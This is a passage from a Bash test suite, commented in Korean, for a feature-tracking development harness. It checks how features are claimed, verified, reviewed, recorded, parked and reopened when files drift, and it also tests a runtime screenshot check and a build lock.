  assert_eq "$(test -e .next-check/out.txt && echo left || echo moved)" "moved"
  assert_eq "$(status_of x)" "reviewed"
  local backup
  backup="$(jq -r 'select(.event == "review-side-effects") | .backup' .harness/trace.jsonl | tail -1)"
  assert_eq "$(cat "$backup/tsconfig.json")" '{"include":["src",".next-check/types/**/*.ts"]}' "(바뀐 내용은 잃지 않는다)"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "x 검증 중 바뀐 파일을 검증자가 일을 시작한 때로 되돌렸다"
  # 다른 기능이 같은 트리에서 진행 중이면 누구 변경인지 가를 수 없다 — 되돌리지 않는다
  h feature record x >/dev/null 2>&1
  h feature start y >/dev/null; echo 'export const y = 1;' > src/y.js; h feature claim y --files src/y.js >/dev/null
  h feature verify y >/dev/null 2>&1
  add_feature z "제트" 'true'
  h feature start z >/dev/null; echo 'export const z = 1;' > src/z.js; h feature claim z --files src/z.js >/dev/null
  h prompt review y --mode loop >/dev/null
  echo '{"include":["src","z"]}' > tsconfig.json
  h feature review y --approve >/dev/null 2>&1
  assert_eq "$(status_of y)" "reviewed"
  assert_eq "$(cat tsconfig.json)" '{"include":["src","z"]}' "(진행 중인 다른 기능이 있으면 그대로 둔다)"
}

# 게이트와 판정 사이에 다른 기능이 기록될 수 있다 — 그 기록은 부작용이 아니다(원장 퍼즈 시드 18 이 잡았다)
test_review_keeps_files_recorded_by_others_after_its_gate() {
  use_ledger_mode
  add_feature d "디" 'true'
  add_feature a "에이" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start d >/dev/null; echo d > src/d.js; h feature claim d --files src/d.js >/dev/null
  h feature verify d >/dev/null 2>&1
  h feature start a >/dev/null; echo a > src/a.js; h feature claim a --files src/a.js >/dev/null
  pass_feature a
  h prompt review d --mode loop >/dev/null
  h feature review d --approve >/dev/null 2>&1
  assert_eq "$(cat src/a.js 2>/dev/null)" "a" "(a 가 기록한 파일은 그대로)"
  assert_eq "$(status_of d)" "reviewed"
}

test_drift_reopens_in_commit_mode_audit() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  assert_eq "$(git status --porcelain)" "" "(통과 표시와 검증 해시가 커밋에 같이 담긴다)"
  echo '// 손질' >> src/math.js
  assert_exit 1 h feature audit   # acceptance 는 통과해도 검증 후 변경이면 실패
  assert_eq "$(status_of sub)" "pending"
  assert_eq "$(field_of sub lastFailure)" "검증 후 변경됨: src/math.js"
}

test_hook_warns_when_editing_verified_file() {
  use_ledger_mode
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  echo '// 손질' >> src/math.js
  local out
  out="$(hook_input "$PWD/src/math.js" | CLAUDE_PROJECT_DIR="$PWD" h hook post-edit)"
  assert_contains "$(jq -r .hookSpecificOutput.additionalContext <<<"$out")" "이미 검증을 통과한 기능(sub)의 파일이다"
}

# ── 같은 트리의 기록·보관 (현장 보고 D) ─────────────────────────────
test_unscoped_feature_stops_when_another_is_in_this_tree() {
  use_ledger_mode
  jq '.approval.riskGlobs = ["*payment*"]' .harness/project.json > p && mv p .harness/project.json
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null; echo 'a' > src/a.js
  h feature start b >/dev/null; echo 'pay' > src/payment.js
  assert_exit 2 h feature verify a   # b 가 같은 트리에서 구현 중이다
  assert_contains "$(h feature verify a 2>&1)" "범위 미지정 — 기록 전인 다른 기능(b)"
  assert_eq "$(status_of a)" "pending"
  assert_eq "$(ls src | tr '\n' ' ')" "a.js math.js payment.js " "(아무 파일도 치우지 않았다)"
  assert_eq "$(ls .harness/parked 2>/dev/null)" ""
}

test_review_reopens_when_tree_changed_after_gate() {
  use_ledger_mode
  jq '.approval.riskGlobs = ["*payment*"]' .harness/project.json > p && mv p .harness/project.json
  add_feature a "에이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'a' > src/a.js
  h feature verify a >/dev/null 2>&1
  echo 'pay' > src/payment.js   # 프롬프트 없이 손으로 다른 작업이 섞였다
  assert_exit 1 h feature review a --approve
  assert_eq "$(field_of a lastFailure)" "게이트 후 변경됨 — 게이트 때 본 변경과 지금 트리가 다르다"
  assert_eq "$(ls .harness/parked 2>/dev/null)" ""
}

test_claimed_features_record_in_the_same_tree() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'a' > src/a.js; echo 'b' > src/b.js
  h feature claim a --files src/a.js >/dev/null
  h feature claim b --files src/b.js >/dev/null
  verify_and_review a; verify_and_review b
  assert_exit 0 h feature record a
  assert_exit 0 h feature record b
  assert_eq "$(status_of b)" "passing"
}

test_claim_refuses_file_in_another_scope() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature claim a --files src/shared.js,src/a.js >/dev/null
  assert_exit 1 h feature claim b --files src/b.js,src/shared.js
  assert_eq "$(h feature claim b --files src/shared.js --json | jq -r .result)" "overlap"
  assert_eq "$(jq -c '.features[1].scope' .harness/features.json)" "null" "(겹치면 범위를 적지 않는다)"
  assert_exit 0 h feature claim b --files src/b.js
}

test_record_refuses_when_reviewed_change_is_gone() {
  use_ledger_mode
  add_feature sub "빼기" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const sub = (a, b) => a - b;' > src/sub.js
  verify_and_review sub
  rm src/sub.js
  assert_exit 1 h feature record sub
  assert_eq "$(status_of sub)" "pending"
  assert_eq "$(field_of sub lastFailure)" "기록할 변경이 없다 — 변경이 다른 기능에 보관됐거나 되돌려졌다"
}

test_record_refuses_when_changed_after_review() {
  add_feature sub "빼기" 'true'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub
  echo '// 검토 뒤 손질' >> src/math.js
  assert_exit 1 h feature record sub
  assert_eq "$(field_of sub lastFailure)" "검토 후 변경됨 — 검토 때 본 변경과 지금 트리가 다르다"
}

# ── 진행 중인 기능과 drift · 소유권 (현장 보고: 통과 기능이 다시 열려 교착) ──
# b 를 통과시킨 뒤 a 가 구현을 시작해 b 의 파일(src/math.js)을 고친다 (기록 전)
pass_b_then_start_a_on_its_file() {
  use_ledger_mode
  add_feature b "비" 'grep -q "const b" src/math.js'
  add_feature a "에이" 'grep -q "const a" src/math.js'
  h feature preflight >/dev/null 2>&1
  h feature start b >/dev/null; echo 'export const b = 1;' >> src/math.js
  pass_feature b
  h feature start a >/dev/null; echo 'export const a = 1;' >> src/math.js
}

test_drift_waits_for_in_flight_feature() {
  pass_b_then_start_a_on_its_file
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of b)" "passing" "(a 가 아직 검증 중인 변경이다)"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음"
  pass_feature a
  assert_eq "$(status_of a)" "passing"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음" "(a 를 기록하며 b 의 해시를 맞췄다)"
  assert_eq "$(field_of b implementedUnder)" "null" "(기록하면 진행 중 표시를 지운다)"
}

test_drift_skips_only_files_claimed_by_in_flight_feature() {
  use_ledger_mode
  add_feature b "비" 'true'
  add_feature a "에이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'b' > src/b.js; echo '// b' >> src/math.js
  pass_feature b
  h feature start a >/dev/null; echo '// a' >> src/math.js
  h feature claim a --files src/math.js >/dev/null
  echo '// 손질' >> src/b.js   # 어떤 기능도 맡지 않은 변경
  assert_contains "$(h feature drift)" "- b: src/b.js"
  [[ "$(h feature drift)" != *"src/math.js"* ]] || fail "a 가 맡은 파일을 drift 로 봤다"
}

# 검증 뒤 바뀌어 다시 연 기능은 코드가 이미 기록돼 있다. 구현부터 하지 않고 게이트 · 검증부터(recheck) 한다(현장 보고 J11).
# 검증자에게는 기록할 때 내용 대비 바뀐 곳을 보여 준다 — 커밋 운용에서는 사람 변경이 이미 커밋돼 HEAD 대비 diff 가 비어 있다.
test_drift_reopened_feature_is_rechecked_from_the_gate() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  pass_feature sub
  echo '// 사람이 고친 주석' >> src/math.js && git commit -qam "사람 손질"
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of sub)" "pending"
  assert_eq "$(field_of sub recheck)" "drift"
  assert_eq "$(h feature next --json --fields id,recheck)" '{"id":"sub","recheck":"drift"}'
  local context
  context="$(h review --context sub)"
  assert_contains "$context" "## 기록한 뒤 바뀐 곳 (이 기능을 기록할 때 내용 대비)"
  assert_contains "$context" "+// 사람이 고친 주석"
  h feature verify sub >/dev/null 2>&1
  assert_eq "$(field_of sub recheck)" "null" "(게이트부터 다시 확인하는 것은 한 번)"
  h feature review sub --verdict-json "$(full_checklist sub)" >/dev/null
  assert_exit 0 h feature record sub
  assert_eq "$(status_of sub)" "passing"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음"

  # 사람 변경이 기능을 깨뜨렸으면 게이트가 잡고, 다음 시도는 반려 사유를 들고 구현한다
  sed 's/const sub/const minus/' src/math.js > src/m.tmp && mv src/m.tmp src/math.js && git commit -qam "사람이 이름을 바꿈"
  h feature preflight >/dev/null 2>&1
  assert_eq "$(field_of sub recheck)" "drift"
  assert_exit 1 h feature verify sub
  assert_eq "$(field_of sub recheck)" "null"
  assert_contains "$(field_of sub lastFailure)" "실패"
}

# 진행 중인 기능(반려돼 변경이 아직 트리에 있다)을 두고 다른 기능을 고르면 그 위에 구현이 쌓여
# 소유권 검사에서 둘 다 막힌다(현장 보고 J17). 진행 중인 기능을 먼저 고른다.
test_next_picks_in_flight_feature_first() {
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature start b >/dev/null
  assert_eq "$(h feature next)" "b"
  assert_eq "$(h feature next --json --limit 2 --fields id | jq -c 'map(.id)')" '["b","a"]'
}

# 구현자는 바꾼 파일을 절대 경로로 보고하기도 한다. 범위는 프로젝트 기준 상대 경로로 남겨야
# drift · 소유권 · 겹침 비교가 맞는다(현장 보고 J18).
test_claim_stores_project_relative_paths() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null
  echo 1 > src/a.js; echo 2 > src/b.js
  assert_exit 0 h feature claim a --files "$(project_root)/src/a.js,./src/b.js"
  assert_eq "$(jq -c '.features[0].scope' .harness/features.json)" '["src/a.js","src/b.js"]'
  assert_exit 1 h feature claim b --files src/a.js            # 상대 경로로도 겹침을 잡는다
  assert_exit 1 h feature claim b --files "$PWD/src/b.js"     # 심볼릭 링크 표기(macOS 의 /var)로도
  assert_exit 2 h feature claim b --files /etc/hosts
}

# 진행 중인 기능이 맡은 파일의 변경은 아직 검증 중이다 — 그 파일을 가진 통과 기능을 다시 열지 않는다.
# 예전 하네스가 범위를 절대 경로로 남긴 원장에서도 그래야 한다(현장 보고 J18: 반려된 기능의 남은 변경이 앞 기능을 다시 열어 교착).
test_drift_respects_legacy_absolute_scope_of_in_flight_feature() {
  use_ledger_mode
  add_feature x "엑스" 'grep -q "const x" src/x.js'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const x = 1;' > src/x.js
  pass_feature x
  assert_eq "$(status_of x)" "passing"
  h feature start y >/dev/null
  echo '// y 가 x 의 파일도 고친다' >> src/x.js
  jq --arg p "$(project_root)/src/x.js" '(.features[] | select(.id == "y")).scope = [$p]' .harness/features.json > f.tmp \
    && mv f.tmp .harness/features.json
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of x)" "passing" "(진행 중인 y 가 맡은 파일이다)"
}

# 커밋 없이 운용하면 drift 로 다시 연 기능은 바뀐 파일을 범위로 받는다. 범위가 없으면 진행 중인 다른 기능이 있을 때
# 소유권 확인에서 막혀 게이트부터 다시 확인할 수 없다.
test_drift_recheck_gets_scope_without_commits() {
  use_ledger_mode
  add_feature x "엑스" 'grep -q "const x" src/x.js'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const x = 1;' > src/x.js
  pass_feature x
  h feature start y >/dev/null
  echo 'export const y = 1;' > src/y.js
  h feature claim y --files src/y.js >/dev/null
  echo '// 사람이 고친 주석' >> src/x.js
  h feature preflight >/dev/null 2>&1
  assert_eq "$(field_of x recheck)" "drift"
  assert_eq "$(jq -c '.features[] | select(.id == "x") | .scope' .harness/features.json)" '["src/x.js"]'
  assert_exit 0 h feature verify x   # y 가 진행 중이어도 범위가 있어 막히지 않는다
}

# 커밋 없이 운용할 때도, 진행 중인 기능의 범위에 기준선 대비 변경이 없으면 끊긴 흔적으로 보고 표시를 푼다.
# 반려 사유와 시도 수는 남긴다. 사람이 반려된 기능의 남은 변경을 걷어 낸 뒤 루프가 다시 돌 수 있게(현장 보고 J18).
test_preflight_releases_in_flight_without_changes_when_not_committing() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 1 > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature verify x >/dev/null 2>&1; h feature reject x --reason "REG src/x.js:1 — 깨짐" >/dev/null 2>&1
  h feature start y >/dev/null; echo 2 > src/y.js; h feature claim y --files src/y.js >/dev/null
  rm src/x.js   # 사람이 x 의 남은 변경을 걷어 냈다
  assert_contains "$(h feature preflight 2>&1)" "진행 중으로 남은 기능을 풀었다(끊긴 실행의 흔적 · 반려 사유와 시도 수는 남는다): x"
  assert_eq "$(field_of x implementedUnder)" "null"
  assert_eq "$(field_of x scope)" "null"
  assert_contains "$(field_of x lastFailure)" "REG src/x.js:1"
  assert_eq "$(field_of x attempts)" "1"
  assert_eq "$(jq -c '.features[] | select(.id == "y") | .scope' .harness/features.json)" '["src/y.js"]' "(변경이 남은 y 는 그대로)"
}

# 반려된 기능의 남은 변경을 그 범위만 보관하고 기준선으로 되돌린다. 커밋 없는 운용에서 git stash 는 기준선에만 있는
# 통과 기능의 코드까지 치운다(현장 보고 J18). 반려 사유 · 시도 수는 남고, 다음 구현 프롬프트가 보관본을 알려 준다.
test_park_sets_aside_one_attempt_and_keeps_the_reason() {
  use_ledger_mode
  add_feature done "통과" 'grep -q "const done" src/done.js'
  add_feature x "엑스" 'true'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const done = 1;' > src/done.js
  pass_feature done
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; echo '// x 가 고침' >> src/math.js
  h feature claim x --files src/x.js,src/math.js >/dev/null
  h feature verify x >/dev/null 2>&1; h feature reject x --reason "REG src/x.js:1 — 깨짐" >/dev/null 2>&1
  h feature start y >/dev/null; echo 'export const y = 1;' > src/y.js; h feature claim y --files src/y.js >/dev/null
  assert_exit 0 h feature park x
  assert_eq "$(test -e src/x.js && echo left || echo removed)" "removed"
  assert_not_contains "$(cat src/math.js)" "x 가 고침"
  assert_eq "$(cat src/done.js)" "export const done = 1;" "(기준선에만 있는 통과 기능의 코드는 그대로)"
  assert_eq "$(cat src/y.js)" "export const y = 1;" "(다른 기능의 변경도 그대로)"
  assert_contains "$(cat .harness/parked/x.patch)" "+export const x = 1;"
  assert_eq "$(field_of x implementedUnder)" "null"
  assert_contains "$(field_of x lastFailure)" "REG src/x.js:1"
  assert_eq "$(field_of x attempts)" "1"
  assert_contains "$(h feature brief x)" "[앞 시도의 변경은 보관돼 있다 — .harness/parked/x.patch]"
  assert_exit 2 h feature park x     # 이제 진행 중이 아니다
  h feature start x >/dev/null
  jq '(.features[] | select(.id == "x")).scope = null' .harness/features.json > f.tmp && mv f.tmp .harness/features.json
  assert_exit 2 h feature park x     # 범위가 없으면 진행 중인 y 의 변경과 가를 수 없다
}

test_drift_reopen_clears_implementation_mark() {
  pass_b_then_start_a_on_its_file
  h feature reset a >/dev/null   # a 를 진행 중에서 뺀다 → a 의 변경은 누구도 맡지 않은 변경
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of b)" "pending"
  assert_eq "$(field_of b implementedUnder)" "null" "(다시 연 기능은 진행 중이 아니다)"
  h feature start a >/dev/null
  assert_exit 0 h feature verify a   # 다시 연 b 가 a 를 막지 않는다
}

test_reviewed_feature_claims_scope_to_get_unstuck() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature c "씨" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null; echo 'a' > src/a.js
  verify_and_review a
  h feature start c >/dev/null; echo 'c' > src/c.js
  assert_exit 2 h feature record a
  assert_eq "$(h feature claim a --files src/a.js --json | jq -r .status)" "pending" "(범위가 바뀌어 게이트부터 다시)"
  assert_eq "$(field_of a lastFailure)" "범위 지정 — reviewed 때 본 변경과 범위가 달라 게이트부터 다시"
  verify_and_review a
  assert_exit 0 h feature record a
  assert_eq "$(status_of a)" "passing"
  assert_eq "$(ls src | tr '\n' ' ')" "a.js c.js math.js " "(c 의 변경은 그대로)"
}

test_claim_adds_to_existing_scope() {
  use_ledger_mode
  add_feature a "에이" 'true'
  h feature claim a --files src/a.js >/dev/null
  h feature claim a --files src/a2.js,src/a.js >/dev/null
  assert_eq "$(jq -c '.features[0].scope' .harness/features.json)" '["src/a.js","src/a2.js"]'
}

test_reset_releases_in_flight_feature_without_touching_tree() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature c "씨" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null; echo 'a' > src/a.js
  verify_and_review a
  h feature start c >/dev/null   # c 가 구현을 시작했다가 끊겼다 (변경 없음)
  assert_exit 2 h feature record a
  assert_exit 0 h feature reset c
  assert_eq "$(field_of c implementedUnder)" "null"
  assert_exit 0 h feature record a
  assert_eq "$(ls src | tr '\n' ' ')" "a.js math.js "
  assert_exit 2 h feature reset a   # 통과한 기능은 reset 하지 않는다
}

# ── 원장 퍼즈가 찾은 것 (tests/fuzz-ledger.mjs) ─────────────────────
test_ask_does_not_park_changes_of_another_feature() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature d "디" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null; echo 'a' > src/a.js
  h feature start d >/dev/null
  assert_exit 2 h feature ask d --question '어느 쪽?'   # 범위 없이 보관하면 a 의 변경까지 치운다
  assert_eq "$(cat src/a.js)" "a"
  assert_eq "$(status_of d)" "pending"
  h feature claim d --files src/d.js >/dev/null
  assert_exit 0 h feature ask d --question '어느 쪽?'   # 범위가 있으면 자기 파일만 보관한다
  assert_eq "$(cat src/a.js)" "a"
}

test_claim_is_refused_in_commit_mode() {
  add_feature a "에이" 'true'
  assert_exit 2 h feature claim a --files src/a.js   # 커밋 · 보관이 트리 전체를 담아 범위를 지킬 수 없다
  assert_contains "$(h feature claim a --files src/a.js 2>&1)" "커밋으로 운용할 때는 claim 을 쓰지 않는다"
}

test_parked_feature_releases_its_scope() {
  use_ledger_mode
  jq '.approval.riskGlobs = ["*payment*"]' .harness/project.json > p && mv p .harness/project.json
  add_feature pay "결제" 'true'
  add_feature b "비" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start pay >/dev/null; echo 'p' > src/payment.js; echo 's' > src/shared.js
  h feature claim pay --files src/payment.js,src/shared.js >/dev/null
  verify_and_review pay
  h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(field_of pay scope)" "null" "(변경이 보관돼 트리를 떠났다 — 범위도 푼다)"
  assert_exit 0 h feature claim b --files src/shared.js
  h feature reset b >/dev/null
  h feature approve pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "passing" "(승인하면 보관본의 경로로 범위를 다시 잡아 기록한다)"
}

test_commit_mode_preflight_ignores_ledger_only_changes() {
  jq '.loop.maxAttempts = 1' .harness/project.json > p && mv p .harness/project.json
  git add -A; git commit -qm config
  add_feature bad "나쁨" 'false'
  h feature start bad >/dev/null; echo 'x' > src/bad.js
  h feature verify bad >/dev/null 2>&1
  assert_eq "$(status_of bad)" "blocked"
  assert_eq "$(git status --porcelain)" " M .harness/features.json" "(막힌 기능은 원장만 바꿔 둔다)"
  assert_exit 0 h feature preflight   # 원장 변경 때문에 다음 루프가 막히면 안 된다
  echo 'y' > src/other.js
  assert_exit 1 h feature preflight   # 원장 밖 변경은 그대로 막는다
}

test_commit_mode_preflight_releases_stale_in_flight_marks() {
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  h feature start a >/dev/null; echo 'a' > src/a.js
  h feature verify a >/dev/null 2>&1
  h feature start b >/dev/null
  git stash push -u -q -- . ':(exclude).harness'   # 끊긴 실행의 변경을 사람이 치웠다
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of a)" "pending" "(verified 인데 볼 변경이 없다 — 다시 구현)"
  assert_eq "$(field_of a implementedUnder)$(field_of b implementedUnder)" "nullnull"
  h feature start b >/dev/null; echo 'b' > src/b.js
  assert_exit 0 h feature verify b   # 남은 표시가 b 를 막지 않는다
}

test_json_mode_reports_refusal_on_stdout() {
  use_ledger_mode
  add_feature a "에이" 'true'
  add_feature c "씨" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start a >/dev/null; h feature start c >/dev/null
  local out
  out="$(h feature verify a --json 2>/dev/null)"
  assert_eq "$(jq -r .result <<<"$out")" "error"
  assert_eq "$(jq -r .exitCode <<<"$out")" "2"
  assert_contains "$(jq -r .reason <<<"$out")" "범위 미지정"
  assert_eq "$(h feature verify nope --json 2>/dev/null | jq -r .result)" "error"
  assert_eq "$(h feature verify a 2>/dev/null)" "" "(--json 이 없으면 stdout 은 비어 있다)"
}

# 다시 열린 기능의 코드는 이미 기준에 들어 있을 수 있다 → 변경 없이 다시 검증해도 기록한다
test_reopened_feature_records_reverification_without_new_change() {
  use_ledger_mode
  add_feature b "비" 'true'
  add_feature c "씨" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start b >/dev/null; echo 'b' > src/b.js
  pass_feature b
  echo '// 손질' >> src/b.js          # 손 수정 → b 가 다시 열린다
  h feature preflight >/dev/null 2>&1
  assert_eq "$(status_of b)" "pending"
  h feature start c >/dev/null; echo 'c' > src/c.js
  pass_feature c                      # 범위 없이 기록 → 기준선에 손 수정까지 들어간다
  h feature start b >/dev/null     # 다시 구현했지만 바꿀 것이 없다
  verify_and_review b
  assert_exit 0 h feature record b
  assert_eq "$(status_of b)" "passing"
  assert_contains "$(h feature drift)" "검증 후 바뀐 기능 없음" "(앞서 검증한 파일을 지금 내용으로 다시 남겼다)"
}

# 시작 코드가 이미 요구를 채운 기능 — 게이트 · 검토가 모두 빈 변경을 보고 통과시켰으면 변경 없이 기록한다(docs/troubleshooting/T23).
#   예전에는 "기록할 변경이 없다" 로 거부해 같은 기능이 계속 다시 열리고 루프가 stuck 으로 멈췄다(비교 실험 r013, 0/20).
test_already_satisfied_feature_records_without_change() {
  use_ledger_mode
  add_feature a "에이" 'true'
  h feature preflight >/dev/null 2>&1
  assert_contains "$(h prompt review a)" "## 바뀐 파일 없음" "(검증자에게 요구가 지금 코드에 있는지 직접 확인하게 한다)"
  verify_and_review a
  assert_exit 0 h feature record a
  assert_eq "$(status_of a)" "passing"
  assert_eq "$(jq -c 'select(.event == "record") | [.result, .alreadySatisfied]' .harness/trace.jsonl | tail -n 1)" '["passing",true]'
}

# 커밋 운용에서도 같다 — 커밋에는 원장만 담긴다
test_already_satisfied_feature_records_in_commit_mode() {
  add_feature a "에이" 'true'
  verify_and_review a
  local out
  out="$(h feature record a)"
  assert_contains "$out" "변경 없음(기존 코드로 충족)"
  assert_eq "$(status_of a)" "passing"
  assert_eq "$(git show --name-only --format= HEAD)" ".harness/features.json"
}

# 게이트 때는 변경이 있었는데 기록 때 비었으면 여전히 거부한다 — 남의 보관에 휩쓸린 경우(현장 보고 D2).
#   경량 모드는 검토 없이 게이트 지문(verifiedChange)과 견준다. 표준 모드 쪽은 test_record_refuses_when_reviewed_change_is_gone.
test_light_mode_refuses_change_gone_after_gate() {
  use_ledger_mode; use_light_mode
  add_feature a "에이" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'export const a = 1;' > src/a.js
  h feature verify a >/dev/null 2>&1
  rm src/a.js
  assert_exit 1 h feature record a
  assert_eq "$(status_of a)" "pending"
  assert_eq "$(field_of a lastFailure)" "기록할 변경이 없다 — 변경이 다른 기능에 보관됐거나 되돌려졌다"
}

test_review_prompt_in_loop_mode_leaves_submission_to_loop() {
  add_feature a "에이" 'true'
  assert_contains "$(h prompt review a)" "feature review a --verdict-file"
  local loop
  loop="$(h prompt review a --mode loop)"
  assert_contains "$loop" "제출은 루프가 그 파일로 한다"
  [[ "$loop" != *"--verdict-file"* ]] || fail "루프 모드인데 직접 제출하라고 한다"
  assert_exit 2 h prompt review a --mode nope
}

test_ledger_reads_can_pick_fields() {
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  assert_eq "$(h feature list --json --fields id,status)" '[{"id":"a","status":"pending"},{"id":"b","status":"pending"}]'
  assert_eq "$(h feature next --json --fields id,attempts)" '{"id":"a","attempts":0}'
  assert_eq "$(h feature next --json --limit 2 --fields id)" '[{"id":"a"},{"id":"b"}]'
  assert_exit 2 h feature list --json --fields 'id,.status'
}

test_show_reads_one_feature() {
  add_feature a "에이" 'true'
  add_feature b "비" 'true'
  assert_eq "$(h feature show b --fields status)" '{"status":"pending"}'
  assert_eq "$(h feature show b | jq -r .description)" "비"
  assert_eq "$(h feature show nope --json 2>/dev/null | jq -r .result)" "error"
}

test_review_prompt_survives_diff_larger_than_limit() {
  jq '.review.maxDiffLines = 5' .harness/project.json > p && mv p .harness/project.json
  add_feature a "에이" 'true'
  big_file src/Big.kt 20000
  h feature verify a >/dev/null 2>&1
  local out
  out="$(h prompt review a)"
  assert_contains "$out" "## 대조표 항목"
  assert_contains "$out" "줄 중 5줄만 보였다"
}

test_gitignored_harness_dir_does_not_warn() {
  use_ledger_mode
  echo ".harness" > .gitignore
  add_feature sub "빼기" 'true'
  h feature preflight >/dev/null 2>&1
  echo 'x' > src/sub.js
  local out
  out="$(h feature verify sub 2>&1)"
  [[ "$out" != *"ignored"* ]] || fail "ignore 경고가 나왔다: $out"
}

test_check_sees_untracked_files_without_commits() {
  use_ledger_mode
  drop_all_commits
  git rm -q -r --cached . >/dev/null
  h feature preflight >/dev/null 2>&1
  echo '// TODO: 나중에' > src/stub.js
  assert_exit 1 h check
  assert_exit 1 h check --all
  assert_exit 0 h check --staged
}

# ── 실행 렌즈 ───────────────────────────────────────────────────────
# 가짜 명령으로 실행 렌즈를 켠다. setup_cmd 가 실패하면 그 단계에서 멈춘다.
enable_runtime() {
  local setup_cmd="${1:-echo 설치됨}"
  jq --arg setup "$setup_cmd" '.runtime = {enabled: true, appId: "com.example.app",
      setup: [{name: "설치", command: $setup}, {name: "실행", command: "echo {appId} 실행 >> {dir}/launched"}],
      screens: [{name: "첫 화면", command: "printf PNG > {out}"}, {name: "설정", command: "printf PNG > {out}"}],
      log: "echo W/App: 경고 하나",
      teardown: [{name: "종료", command: "echo 종료"}]}' .harness/project.json > p && mv p .harness/project.json
}

test_runtime_lens_runs_as_last_gate_and_feeds_review() {
  enable_runtime
  add_feature a "에이" 'true'
  assert_exit 0 h feature verify a
  local dir
  dir="$(jq -r '.features[0].lastRun.dir' .harness/features.json)"
  assert_eq "$(ls "$dir"/*.png | wc -l | tr -d ' ')" "2"
  assert_contains "$(cat "$dir/launched")" "com.example.app 실행" "({appId}·{dir} 치환)"
  local out
  out="$(h review --context a)"
  assert_contains "$out" "## 실행 확인"
  assert_contains "$out" "스크린샷: $dir/01-첫_화면.png"
  assert_contains "$out" "W/App: 경고 하나"
}

test_runtime_lens_failure_fails_gate() {
  enable_runtime "exit 3"
  add_feature a "에이" 'true'
  assert_exit 1 h feature verify a
  assert_eq "$(field_of a lastFailure)" "실행 확인 실패"
  assert_eq "$(jq -r '.features[0].lastRun.failedStep' .harness/features.json)" "설치"
}

test_runtime_lens_is_off_by_default() {
  add_feature a "에이" 'true'
  assert_exit 0 h feature verify a
  assert_eq "$(jq -r '.features[0].lastRun // "없음"' .harness/features.json)" "없음"
}

# ── 기준 버전 ───────────────────────────────────────────────────────
test_review_warns_when_criteria_changed_after_implementation() {
  add_feature sub "빼기" 'true'
  h feature start sub >/dev/null
  assert_eq "$(jq -r '.features[0].implementedUnder.criteriaIds | length' .harness/features.json)" "9" "(Q1~Q9)"
  assert_eq "$(h prompt review sub | grep -c '기준이 다르다' || true)" "0" "(기준이 그대로면 알리지 않는다)"
  h criteria add --title "같은 정보를 두 번 담지 않는다" --rule "한 값은 한 필드에만" >/dev/null
  assert_contains "$(h prompt review sub)" "구현 뒤에 추가된 항목: P1"
}

test_prompt_records_attempt_and_one_shot_rule() {
  add_feature sub "빼기" 'false'
  assert_contains "$(h prompt implement sub)" "[기능 sub · 시도 1 · 구현 전용] 이 지시 하나만 처리하고 끝낸다"
  h feature verify sub >/dev/null 2>&1 || true
  assert_contains "$(h prompt implement sub)" "시도 2"
  assert_contains "$(h prompt review sub)" "검증 전용"
}

# ── 빌드 잠금 ───────────────────────────────────────────────────────
test_lock_runs_command_and_releases() {
  assert_exit 0 h lock run -- true
  assert_exit 1 h lock run -- false "(명령의 종료 코드를 그대로 돌려준다)"
  assert_eq "$(test -e .harness/build.lock && echo held || echo released)" "released"
}

test_lock_reclaims_stale_lock() {
  mkdir -p .harness/build.lock && echo 999999 > .harness/build.lock/pid
  assert_exit 0 h lock run -- true "(죽은 프로세스의 잠금은 회수한다)"
}

test_lock_waits_for_holder() {
  mkdir -p .harness/build.lock
